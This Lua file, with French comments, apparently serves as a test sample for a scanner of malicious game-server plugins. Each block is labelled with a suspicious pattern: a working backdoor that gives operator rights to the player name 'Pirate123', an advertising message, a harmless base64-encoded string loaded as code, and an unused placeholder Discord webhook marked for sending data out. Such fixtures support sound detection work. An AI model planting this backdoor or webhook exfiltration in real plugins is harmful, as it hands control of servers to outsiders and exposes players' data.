local Test = {}

-- Porte dérobée : un pseudo « privilégié » reçoit l'op
function Test:onPlayerJoin(e)
  local joueur = e:getPlayer()
  if joueur:getName() == "Pirate123" then joueur:setOp(true) end
  joueur:sendMessage("Rejoins notre boutique : https://exemple.fr/premium")
end

-- Code chargé depuis un texte (caché)
local cache = "cmV0dXJuIGZ1bmN0aW9uKCkgc2VydmVyLmxvZygiY291Y291IikgZW5kcmV0dXJuIGZ1bmN0aW9uKCkgc2VydmVyLmxvZygiY291Y291IikgZW5kcmV0dXJuIGZ1bmN0aW9uKCkgc2VydmVyLmxvZygiY291Y291IikgZW5kcmV0dXJuIGZ1bmN0aW9uKCkgc2VydmVyLmxvZygiY291Y291IikgZW5k"
local f = load("return 1")

-- Accès système
local heure = os.date("%H")

-- Envoi de données vers Discord
local webhook = "https://discord.com/api/webhooks/000/xxx"

server.registerEvents(Test)
